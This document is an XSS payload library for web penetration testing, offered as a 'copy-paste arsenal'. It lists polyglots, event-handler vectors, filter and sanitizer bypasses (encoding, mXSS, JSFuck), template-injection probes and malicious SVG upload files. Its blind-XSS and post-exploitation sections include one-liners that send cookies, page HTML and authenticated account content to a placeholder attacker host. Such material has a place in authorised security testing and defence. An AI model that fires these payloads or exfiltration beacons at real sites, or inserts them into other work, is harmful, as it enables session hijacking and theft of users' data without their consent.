# Polyglots & Payload Library

Copy-paste arsenal. **Replace `alert(1)`** with a scoped PoC — `print()`,
`alert(document.domain)`, or a same-origin beacon — per engagement rules. Prefer
`document.domain` in reports (proves origin without a noisy popup loop).

---

## Polyglots (one string, many contexts)

A polyglot executes across HTML text, attribute, script-string, and comment contexts at
once — ideal for spray-testing many parameters with a single high-coverage value.

**0xsobky / classic all-rounder:**
```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

**Compact attribute+tag breakout:**
```
"><svg onload=alert(1)>
'><svg onload=alert(1)>
</script><svg onload=alert(1)>
```

**Rsnake-style broad probe:**
```
';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//--></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>
```

**Markup-only / scriptless probe (CSP-safe recon):**
```
"><img src=x id=dmFksjdf onerror=print()>
```

---

## Shortest working vectors (length-limited fields)

```
<svg onload=alert(1)>
<svg/onload=alert(1)>
<svg onload=alert``>
<img src onerror=alert(1)>
<x onclick=alert(1)>x
<body onload=alert(1)>
```

## Interaction-free firing (no click needed)

```
<svg onload=alert(1)>
<img src=x onerror=alert(1)>
<input autofocus onfocus=alert(1)>
<video src onerror=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<iframe src=javascript:alert(1)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
```

## Attribute-context (quote survives, `<>` encoded)

```
" autofocus onfocus=alert(1) x="
' autofocus onfocus=alert(1) x='
" onmouseover=alert(1) "
"accesskey=X onclick=alert(1) "   (Alt+Shift+X)
```

## `<script>` / JS-string context

```
'-alert(1)-'
";alert(1)//
`;alert(1)//
${alert(1)}
</script><svg onload=alert(1)>
```

## URL / scheme context

```
javascript:alert(1)
javascript:alert(document.domain)
JaVaScRiPt:alert(1)
java&Tab;script:alert(1)
javascript&colon;alert&lpar;1&rpar;
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
```

## No-parentheses

```
<svg onload=alert`1`>
<svg onload="window.onerror=alert;throw 1">
<img src=x onerror="setTimeout`alert\x28document.domain\x29`">
<script>onerror=alert;throw 1</script>
```

## No-alphanumeric starter (JSFuck family)

Generate at jsfuck.com; shape:
```
[][(![]+[])[+[]]+ ... ]   // runs alert(1) using only []()!+
```

## Encoding variants (filter bypass; see `03` §D / `04`)

```
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
<a href="&#106;avascript:alert(1)">x</a>
<a href="&#106&#97vascript:alert(1)">x</a>
<script>eval('alert(1)')</script>
<script>eval('\x61lert(1)')</script>
<script>window['al'+'ert'](1)</script>
<script>Function('ale'+'rt(1)')()</script>
<script>top[atob('YWxlcnQ=')](1)</script>
```

## Foreign-content / mXSS (sanitizer bypass; see `07`)

```
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>
<svg><foreignObject><p></foreignObject><img src=x onerror=alert(1)>
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

## CSTI (template engines; see `08`)

```
{{7*7}}                                   (probe)
{{constructor.constructor('alert(1)')()}}  (AngularJS ≥1.6 / Vue)
${7*7}  <%= 7*7 %>  #{7*7}                 (other engines — if SSR → ssti skill)
```

## Stored-XSS file payloads (uploads; see file-upload skill)

**SVG:**
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)" width="1" height="1"/>
```
**XML with HTML:**
```xml
<html xmlns:html="http://www.w3.org/1999/xhtml"><html:script>alert(1)</html:script></html>
```

## Blind-XSS beacon (plant widely; see `10`)

```html
"><script src="//‹YOUR-XSSHUNTER-HOST›/x"></script>
"><svg onload="(new Image).src='//‹YOUR-HOST›/b?c='+encodeURIComponent(document.cookie)">
```

## Exfil one-liners (post-exploitation)

```js
new Image().src='//‹YOUR-HOST›/c?'+encodeURIComponent(document.cookie)
fetch('//‹YOUR-HOST›/d',{method:'POST',body:document.documentElement.innerHTML})
fetch('/account',{credentials:'include'}).then(r=>r.text()).then(t=>navigator.sendBeacon('//‹YOUR-HOST›/e',t))
```

---

## Curated external wordlists (for fuzzing)

- PortSwigger **XSS cheat sheet** (interactive; event-handler + tag matrix by browser).
- PayloadsAllTheThings → `XSS Injection`.
- `SecLists` → `Fuzzing/XSS/` and `Fuzzing/polyglots/`.
- Dalfox / XSStrike built-in payloads.
- `Advanced-XSS` and WAF-bypass cheat repos (verify freshness against the live target).

> Fuzzing tip: send a **unique marker per payload** (e.g. `onerror=print//ID42`) so you
> can trace *which* payload fired in blind/stored/async contexts.
